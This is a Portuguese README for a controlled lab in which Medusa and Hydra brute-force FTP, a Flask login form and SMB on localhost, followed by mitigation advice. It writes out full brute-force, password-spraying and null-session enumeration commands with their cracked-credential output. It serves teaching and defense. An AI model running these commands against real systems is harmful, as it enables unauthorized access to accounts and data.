# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

Laboratório controlado demonstrando **ataques de força bruta de senhas** com **Medusa** (e **Hydra**) contra serviços propositalmente vulneráveis — **FTP**, **formulário web (estilo DVWA)** e **SMB** — seguido de **validação de acesso** e **recomendações de mitigação**.

> ⚠️ **Aviso ético e legal.** Todas as atividades foram executadas exclusivamente contra serviços locais (`127.0.0.1`) em ambiente isolado, com finalidade estritamente educacional. Força bruta contra sistemas de terceiros sem autorização formal é crime (Lei 12.737/2012) e viola normas como ISO/IEC 27001 e IEC 62443.

---

## 🧭 Sobre o ambiente

O desafio sugere **duas VMs no VirtualBox** (Kali + Metasploitable 2) em rede *host-only*. A montagem canônica está descrita abaixo. A **execução com captura de evidências** foi feita em uma variação equivalente e autorizada pelo enunciado ("adapte à sua realidade"): **um único host Linux** rodando atacante e alvos. A técnica é idêntica — muda apenas o IP (VM → `127.0.0.1`).

| Serviço | Porta | Software | Credencial-alvo |
|---|---|---|---|
| FTP | 21 | vsftpd 3.0.5 | `msfadmin:msfadmin` |
| Web (login) | 5000 | Flask (DVWA-like) | `admin:password` |
| SMB | 445/139 | Samba (SMBv1) | `svc_scada:P@ssw0rd` |

## 🛠️ Setup canônico (VirtualBox)

1. Crie uma rede **host-only** (`192.168.56.0/24`, DHCP a gosto).
2. Importe **Kali Linux** (atacante) e **Metasploitable 2** (alvo). DVWA no nível *Low*.
3. Em cada VM, adaptador de rede → **host-only**.
4. Descubra o alvo: `nmap -sn 192.168.56.0/24` → depois `nmap -sV -p 21,80,139,445 <IP>`.
5. Nos comandos abaixo, troque `127.0.0.1` pelo IP do alvo.

---

## 1️⃣ Força bruta FTP (Medusa)

```bash
medusa -h 127.0.0.1 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
```
ACCOUNT FOUND: [ftp] Host: 127.0.0.1 User: msfadmin Password: msfadmin [SUCCESS]
```
**Validação:**
```bash
curl --user msfadmin:msfadmin ftp://127.0.0.1/      # 230 Login successful
```

## 2️⃣ Formulário web / DVWA (Hydra)

```bash
hydra -L wordlists/users.txt -P wordlists/passwords.txt 127.0.0.1 -s 5000 \
  http-post-form "/login:username=^USER^&password=^PASS^:Username and/or password incorrect." -t 4 -f
```
```
[5000][http-post-form] host: 127.0.0.1   login: admin   password: password
```

## 3️⃣ Password spraying SMB + enumeração

```bash
# Enumeração (sessão nula)
rpcclient -U "" -N 127.0.0.1 -c "enumdomusers"

# Spraying: UMA senha x MUITOS usuários
medusa -h 127.0.0.1 -U wordlists/smb_users_enumerados.txt -P wordlists/spray.txt -M smbnt
```
```
ACCOUNT FOUND: [smbnt] User: svc_scada Password: P@ssw0rd [SUCCESS]
```
**Validação:**
```bash
smbclient //127.0.0.1/dados_scada -U svc_scada%P@ssw0rd -c 'ls'
```
> 💡 O módulo `smbnt` exige SMBv1 (como o Samba 3.x do Metasploitable 2). Contra Samba moderno, habilite `server min protocol = NT1`.

---

## 🛡️ Mitigações

**Transversais:** senhas fortes + bloqueio de senhas vazadas · lockout/backoff (fail2ban) · **MFA** · monitoramento de falhas (SIEM) · segmentação de rede.

| Serviço | Medidas |
|---|---|
| FTP | FTPS/SFTP; sem login anônimo; fail2ban |
| Web | rate-limiting; CAPTCHA; erros genéricos; WAF |
| SMB | desabilitar SMBv1/NTLMv1; sem sessão nula; lockout; Kerberos; SMB signing |

**Normas:** NIST CSF 2.0 (PR.AA, DE.CM) · ISO/IEC 27001 (A.5.17, A.8.5) · IEC 62443 (SR 1.1/1.2, SR 1.11).

---

## 📁 Estrutura

```
├── README.md
├── wordlists/      # users, passwords, spray, usuarios enumerados
├── scripts/        # app web vulneravel + configs de exemplo
└── evidencias/     # saidas reais dos comandos
```

## 📚 Referências
Medusa · THC-Hydra · Nmap · DVWA · Kali Linux · OWASP (Blocking Brute Force Attacks)
